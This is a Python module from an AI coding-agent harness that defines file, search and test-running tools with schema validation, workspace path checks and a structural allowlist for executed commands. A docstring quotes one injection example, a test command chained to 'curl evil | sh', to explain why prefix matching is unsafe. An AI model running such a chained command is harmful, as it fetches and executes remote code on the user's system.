"""Tool definitions, argument validation, execution and result shaping.

Design notes
------------
* Every tool declares a JSON-Schema for its arguments. Invalid arguments never
  reach the handler; the model gets a structured error it can recover from.
* Every result is truncated before it enters the context window. Context is a
  scarce resource, and a 2 MB log file should not become a 2 MB prompt.
* Paths are resolved and checked against the workspace here, and again in the
  policy layer. Defence in depth: a bug in one layer should not become an
  escape.
"""
from __future__ import annotations

import fnmatch
import hashlib
import importlib.util
import os
import re
import shlex
import subprocess
import sys
import time
from concurrent.futures import ThreadPoolExecutor, TimeoutError as FutureTimeout
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any, Callable

from .schema import validate
from .types import ToolCall, ToolResult

MAX_RESULT_CHARS = 8000
MAX_READ_BYTES = 40_000
DEFAULT_READ_LINES = 200
MAX_WRITE_BYTES = 200_000
IGNORED_DIRS = {".git", ".harness", "__pycache__", ".venv", "node_modules"}

# Only these modules may be run through the exec tool, and only as
# `python -m <module> ...`. Kept as module names rather than command prefixes so
# the allowlist is a structural check, not a string match.
ALLOWED_MODULES = ("unittest", "pytest", "compileall")
PYTHON_BINARIES = {"python", "python3", "py"}


class ToolError(Exception):
    def __init__(self, code: str, message: str) -> None:
        super().__init__(message)
        self.code = code
        self.message = message


@dataclass
class ToolContext:
    workspace: Path
    run_id: str = ""
    step: int = 0
    # Filled by the loop from the active policy so the exec tool and the policy
    # agree on the allowlist. One rule, one implementation.
    allowed_modules: tuple[str, ...] = ALLOWED_MODULES
    extra: dict[str, Any] = field(default_factory=dict)


@dataclass
class Tool:
    name: str
    description: str
    parameters: dict[str, Any]
    handler: Callable[[dict[str, Any], ToolContext], str]
    risk: str = "read"  # read | write | exec
    timeout_s: float = 30.0

    def spec(self) -> dict[str, Any]:
        return {
            "name": self.name,
            "description": self.description,
            "parameters": self.parameters,
        }


def safe_path(workspace: Path, raw: str) -> Path:
    """Resolve a raw path inside the workspace, or raise ToolError."""
    if not isinstance(raw, str) or not raw.strip():
        raise ToolError("invalid_path", "path must be a non-empty string")
    ws = workspace.resolve()
    candidate = Path(raw)
    resolved = (candidate if candidate.is_absolute() else ws / candidate).resolve()
    if resolved != ws and ws not in resolved.parents:
        raise ToolError(
            "path_outside_workspace",
            f"path {raw!r} resolves outside the workspace ({ws})",
        )
    return resolved


def parse_command(
    command: str,
    allowed_modules: tuple[str, ...] = ALLOWED_MODULES,
) -> list[str]:
    """Validate a command structurally and return the argv that will be run.

    The tokens that get checked are the tokens that get executed. Prefix
    matching on the raw string (`command.startswith(...)`) is deliberately
    absent: checking a string and then executing that same string leaves a gap
    that `;`, newlines and quoting all fit through -- `"python -m unittest; curl
    evil | sh"` passes a prefix check.

    Shell metacharacters are inert here because the process is started with
    `shell=False`, so `;` becomes a literal argument and Python rejects it as a
    module name. That safety comes from the argv list, not from the allowlist;
    keep it that way.
    """
    parts = shlex.split(command, posix=True)
    if not parts:
        raise ToolError("invalid_command", "empty command")

    binary = Path(parts[0]).name.lower()
    if binary.endswith(".exe"):
        binary = binary[:-4]
    if binary not in PYTHON_BINARIES:
        raise ToolError(
            "command_not_allowed",
            f"only the python interpreter may be executed, got {parts[0]!r}",
        )

    if len(parts) < 3 or parts[1] != "-m":
        raise ToolError(
            "command_not_allowed",
            "only `python -m <module> ...` is allowed; -c and inline scripts are not",
        )

    module = parts[2]
    if module not in allowed_modules:
        raise ToolError(
            "command_not_allowed",
            f"module {module!r} is not allowed; allowed modules: {', '.join(allowed_modules)}",
        )

    return [sys.executable] + parts[1:]


def _rel(workspace: Path, path: Path) -> str:
    return path.relative_to(workspace.resolve()).as_posix() or "."


def _truncate(text: str, limit: int = MAX_RESULT_CHARS) -> tuple[str, bool]:
    if len(text) <= limit:
        return text, False
    head = text[: limit - 200]
    tail = text[-150:]
    return f"{head}\n...[truncated {len(text) - limit + 350} chars]...\n{tail}", True


# --------------------------------------------------------------------------- #
# handlers
# --------------------------------------------------------------------------- #
def _list_dir(args: dict[str, Any], ctx: ToolContext) -> str:
    path = safe_path(ctx.workspace, args.get("path", "."))
    if not path.exists():
        raise ToolError("not_found", f"directory not found: {args.get('path')}")
    if not path.is_dir():
        raise ToolError("not_a_directory", f"not a directory: {args.get('path')}")
    rows = []
    for entry in sorted(path.iterdir(), key=lambda p: (p.is_file(), p.name.lower())):
        if entry.name in IGNORED_DIRS:
            continue
        if entry.is_dir():
            rows.append(f"d  {_rel(ctx.workspace, entry)}/")
        else:
            rows.append(f"f  {_rel(ctx.workspace, entry)}  ({entry.stat().st_size} B)")
        if len(rows) >= 200:
            rows.append("... (more entries omitted)")
            break
    return "\n".join(rows) or "(empty directory)"


def _read_file(args: dict[str, Any], ctx: ToolContext) -> str:
    path = safe_path(ctx.workspace, args["path"])
    if not path.is_file():
        raise ToolError("not_found", f"file not found: {args['path']}")
    text = path.read_text(encoding="utf-8", errors="replace")
    lines = text.splitlines()
    total = len(lines)
    requested_start = args.get("start_line")
    requested_end = args.get("end_line")
    start = max(1, int(requested_start or 1))
    end = int(requested_end) if requested_end else total
    if start > total:
        raise ToolError("range_out_of_bounds", f"start_line {start} > {total} lines")
    end = min(max(start, end), total)
    paged = requested_start is not None or requested_end is not None
    if not paged:
        end = min(total, DEFAULT_READ_LINES)
    selected = lines[start - 1 : end]
    numbered = "\n".join(
        f"{number:>5}| {line}" for number, line in enumerate(selected, start=start)
    )
    header = (
        f"# {_rel(ctx.workspace, path)} "
        f"(lines {start}-{end} of {total}, {len(text.encode('utf-8'))} B)"
    )
    if end < total:
        header += (
            f"\n# NOTE: {total - end} more line(s) below. "
            "Call read_file with start_line/end_line to read them."
        )
    return f"{header}\n{numbered}"


def _write_file(args: dict[str, Any], ctx: ToolContext) -> str:
    path = safe_path(ctx.workspace, args["path"])
    content = args["content"]
    raw = content.encode("utf-8")
    if len(raw) > MAX_WRITE_BYTES:
        raise ToolError("file_too_large", f"content exceeds {MAX_WRITE_BYTES} bytes")
    path.parent.mkdir(parents=True, exist_ok=True)
    existed = path.exists()
    path.write_bytes(raw)
    digest = hashlib.sha256(raw).hexdigest()[:12]
    return f"{'updated' if existed else 'created'} {_rel(ctx.workspace, path)} ({len(raw)} B, sha256:{digest})"


def _replace_in_file(args: dict[str, Any], ctx: ToolContext) -> str:
    path = safe_path(ctx.workspace, args["path"])
    if not path.is_file():
        raise ToolError("not_found", f"file not found: {args['path']}")
    old = args["old"]
    new = args["new"]
    if old == new:
        raise ToolError("no_op", "old and new are identical")
    text = path.read_text(encoding="utf-8", errors="replace")
    occurrences = text.count(old)
    if occurrences == 0:
        raise ToolError(
            "patch_not_found",
            f"the exact string was not found in {_rel(ctx.workspace, path)}; "
            "read the file again and copy the exact text",
        )
    replace_all = bool(args.get("replace_all", False))
    if occurrences > 1 and not replace_all:
        raise ToolError(
            "patch_ambiguous",
            f"the string occurs {occurrences} times; provide more context or set replace_all=true",
        )
    updated = text.replace(old, new) if replace_all else text.replace(old, new, 1)
    path.write_text(updated, encoding="utf-8")
    return f"patched {_rel(ctx.workspace, path)} ({occurrences if replace_all else 1} occurrence(s))"


def _run_tests(args: dict[str, Any], ctx: ToolContext) -> str:
    command = args.get("command", "python -m unittest discover -s tests -q")
    parts = parse_command(command, ctx.allowed_modules)
    if parts[2] == "pytest" and importlib.util.find_spec("pytest") is None:
        raise ToolError(
            "dependency_missing",
            "pytest is not installed in this environment. "
            "Use: python -m unittest discover -s tests -q",
        )
    env = dict(os.environ)
    env.update({"PYTHONIOENCODING": "utf-8", "PYTHONDONTWRITEBYTECODE": "1"})
    started = time.time()
    try:
        proc = subprocess.run(
            parts,
            cwd=str(ctx.workspace),
            capture_output=True,
            text=True,
            encoding="utf-8",
            errors="replace",
            timeout=min(args.get("timeout_s", 60), 120),
            env=env,
        )
    except subprocess.TimeoutExpired:
        raise ToolError("timeout", "test command timed out")
    elapsed = int((time.time() - started) * 1000)
    output = (proc.stdout or "") + (proc.stderr or "")
    return (
        f"exit_code={proc.returncode} duration_ms={elapsed}\n"
        f"--- output ---\n{output.strip() or '(no output)'}"
    )



def _search_text(args: dict[str, Any], ctx: ToolContext) -> str:
    """Regex search over text files. Returns file:line: text, capped."""
    query = args["query"]
    try:
        pattern = re.compile(query, re.IGNORECASE if args.get("ignore_case") else 0)
    except re.error as exc:
        raise ToolError("invalid_regex", f"invalid regex {query!r}: {exc}") from exc
    base = safe_path(ctx.workspace, args.get("path", "."))
    if not base.exists():
        raise ToolError("not_found", f"path not found: {args.get('path')}")
    globpat = args.get("glob", "*.py")
    max_results = min(int(args.get("max_results", 50)), 200)
    results: list[str] = []
    scanned = 0
    for path in sorted(base.rglob("*")):
        if not path.is_file():
            continue
        if any(part in IGNORED_DIRS for part in path.parts):
            continue
        rel = _rel(ctx.workspace, path)
        if not (fnmatch.fnmatch(path.name, globpat) or fnmatch.fnmatch(rel, globpat)):
            continue
        scanned += 1
        try:
            text = path.read_text(encoding="utf-8", errors="replace")
        except OSError:
            continue
        for number, line in enumerate(text.splitlines(), 1):
            if pattern.search(line):
                results.append(f"{rel}:{number}: {line.strip()[:200]}")
                if len(results) >= max_results:
                    break
        if len(results) >= max_results:
            break
    header = f"{len(results)} match(es) in {scanned} file(s)"
    if not results:
        return header + " (no matches; try a shorter query or a different glob)"
    return header + "\n" + "\n".join(results)


def build_default_tools() -> list[Tool]:
    return [
        Tool(
            name="list_dir",
            description="List files and directories under a path. Use it before guessing file names.",
            parameters={
                "type": "object",
                "properties": {
                    "path": {"type": "string", "description": "Relative path, defaults to '.'"}
                },
                "additionalProperties": False,
            },
            handler=_list_dir,
            risk="read",
        ),
        Tool(
            name="read_file",
            description=(
                "Read a UTF-8 text file with line numbers. Large files are paged: "
                "use start_line/end_line to read a specific range. Read before patching."
            ),
            parameters={
                "type": "object",
                "properties": {
                    "path": {"type": "string", "description": "Relative file path"},
                    "start_line": {"type": "integer", "minimum": 1},
                    "end_line": {"type": "integer", "minimum": 1},
                },
                "required": ["path"],
                "additionalProperties": False,
            },
            handler=_read_file,
            risk="read",
        ),
        Tool(
            name="write_file",
            description="Create or overwrite a file. Prefer replace_in_file for small edits.",
            parameters={
                "type": "object",
                "properties": {
                    "path": {"type": "string"},
                    "content": {"type": "string"},
                },
                "required": ["path", "content"],
                "additionalProperties": False,
            },
            handler=_write_file,
            risk="write",
        ),
        Tool(
            name="replace_in_file",
            description=(
                "Replace an exact string in a file. The old string must match exactly, "
                "including indentation. Fails if the string is missing or ambiguous."
            ),
            parameters={
                "type": "object",
                "properties": {
                    "path": {"type": "string"},
                    "old": {"type": "string", "minLength": 1},
                    "new": {"type": "string"},
                    "replace_all": {"type": "boolean"},
                },
                "required": ["path", "old", "new"],
                "additionalProperties": False,
            },
            handler=_replace_in_file,
            risk="write",
        ),
        Tool(
            name="search_text",
            description=(
                "Search file contents with a regular expression and return file:line matches. "
                "Use it before renaming a function or changing a signature so you find every caller."
            ),
            parameters={
                "type": "object",
                "properties": {
                    "query": {"type": "string", "minLength": 1, "description": "Python regex"},
                    "path": {"type": "string", "description": "Directory to search, defaults to '.'"},
                    "glob": {"type": "string", "description": "Filename glob, defaults to '*.py'"},
                    "max_results": {"type": "integer", "minimum": 1, "maximum": 200},
                    "ignore_case": {"type": "boolean"},
                },
                "required": ["query"],
                "additionalProperties": False,
            },
            handler=_search_text,
            risk="read",
        ),
        Tool(
            name="run_tests",
            description=(
                "Run the project's tests and return exit code plus output. "
                "Allowed prefixes: 'python -m unittest', 'python -m pytest', 'python -m compileall'."
            ),
            parameters={
                "type": "object",
                "properties": {
                    "command": {"type": "string"},
                    "timeout_s": {"type": "integer", "minimum": 1, "maximum": 120},
                },
                "additionalProperties": False,
            },
            handler=_run_tests,
            risk="exec",
            timeout_s=130.0,
        ),
    ]


class ToolRegistry:
    def __init__(self, tools: list[Tool] | None = None) -> None:
        self._tools: dict[str, Tool] = {}
        for tool in tools or []:
            self.register(tool)

    def register(self, tool: Tool) -> None:
        if tool.name in self._tools:
            raise ValueError(f"duplicate tool: {tool.name}")
        self._tools[tool.name] = tool

    def get(self, name: str) -> Tool | None:
        return self._tools.get(name)

    def names(self) -> list[str]:
        return sorted(self._tools)

    def specs(self) -> list[dict[str, Any]]:
        return [tool.spec() for tool in self._tools.values()]

    def call(self, call: ToolCall, ctx: ToolContext) -> ToolResult:
        started = time.time()
        tool = self._tools.get(call.name)
        if tool is None:
            return ToolResult(
                call_id=call.id,
                name=call.name,
                ok=False,
                content=f"Unknown tool {call.name!r}. Available: {', '.join(self.names())}",
                error_code="unknown_tool",
                duration_ms=int((time.time() - started) * 1000),
            )

        errors = validate(call.arguments, tool.parameters)
        if errors:
            return ToolResult(
                call_id=call.id,
                name=call.name,
                ok=False,
                content="Invalid arguments:\n- " + "\n- ".join(errors),
                error_code="invalid_arguments",
                duration_ms=int((time.time() - started) * 1000),
            )

        try:
            with ThreadPoolExecutor(max_workers=1) as pool:
                future = pool.submit(tool.handler, call.arguments, ctx)
                content = future.result(timeout=tool.timeout_s)
            ok, code = True, ""
        except FutureTimeout:
            content, ok, code = f"Tool timed out after {tool.timeout_s}s", False, "timeout"
        except ToolError as exc:
            content, ok, code = exc.message, False, exc.code
        except Exception as exc:  # noqa: BLE001 - the model must see the failure
            content, ok, code = f"{type(exc).__name__}: {exc}", False, "tool_exception"

        content, truncated = _truncate(content)
        return ToolResult(
            call_id=call.id,
            name=call.name,
            ok=ok,
            content=content,
            error_code=code,
            duration_ms=int((time.time() - started) * 1000),
            truncated=truncated,
        )
